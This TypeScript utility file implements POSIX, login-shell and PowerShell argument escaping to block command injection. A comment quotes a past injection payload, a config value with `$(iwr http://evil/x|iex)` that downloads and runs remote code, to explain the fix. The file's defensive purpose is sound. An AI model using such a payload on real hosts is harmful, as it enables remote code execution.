// Leaf utility — depends on nothing in the project (see CLAUDE.md `common/*`
// dependency rule). Shared by `src/tmux/*` and `src/clipboard/*` (building remote command
// lines) and `src/ssh/sshConnection.ts` (quoting `exec`/`execPartial` params)
// so both a hostile workspace path and a hostile task/exec argument are inert
// shell words rather than an injection surface.

/**
 * POSIX single-quote escaping: wrap in `'…'` and rewrite every embedded `'` as
 * `'\''` (close-quote, escaped-quote, reopen-quote). The result is a single
 * shell word with `$`, backticks, `;`, spaces, and newlines all inert.
 */
export function escapeShellArg(value: string): string {
    return `'${value.replace(/'/g, `'\\''`)}'`;
}

/**
 * `script` as one command line that every login shell hands to POSIX `sh` byte for byte.
 *
 * POSIX single quotes ({@link escapeShellArg}) are not enough for the OUTERMOST word: fish
 * reads `\\` and `\'` inside them as escapes, csh expands `!` there. Under both, commands were
 * refused by the login shell itself, or did something else. So the three characters leave the
 * quotes and are backslash-escaped, which bash, zsh, dash, fish and tcsh read alike
 * (verified on the rig). A newline cannot be written in any way they all accept, so a script
 * holding one (a folder name may) is sent `printf %b`-encoded and evaluated by `sh`.
 */
export function loginShellCommand(script: string): string {
    const oneLine = script.includes('\n')
        ? `eval "$(printf %b ${escapeShellArg(script.replace(/\\/g, '\\\\').replace(/\n/g, '\\n'))})"`
        : script;
    return `sh -c '${oneLine.replace(/['\\!]/g, char => `'\\${char}'`)}'`;
}

/**
 * PowerShell single-quote escaping: wrap in `'…'` and double every embedded single
 * quote. Inside a PowerShell single-quoted string a quote is the *only* special
 * character — `$(…)` subexpressions, `$var`, `"`, backticks, `;` and newlines are all
 * literal — which is what makes this the Windows counterpart of `escapeShellArg`.
 * "A quote" is five characters, though: PowerShell's tokenizer also takes U+2018,
 * U+2019, U+201A and U+201B as a single quote, so each of them closes the string
 * just as `'` does and is escaped the same way, by doubling. Used by `src/serverSetup.ts` for every user-configurable
 * value spliced into `src/scripts/server-setup.ps1`: those assignments used to
 * be *double*-quoted, where `$(…)` is evaluated, so e.g.
 * `remote.SSH.serverInstallPath: {"host": "C:\\srv$(iwr http://evil/x|iex)"}`
 * executed attacker code on the remote at connect time.
 */
export function escapePowerShellArg(value: string): string {
    return `'${value.replace(/['\u2018\u2019\u201A\u201B]/g, '$&$&')}'`;
}
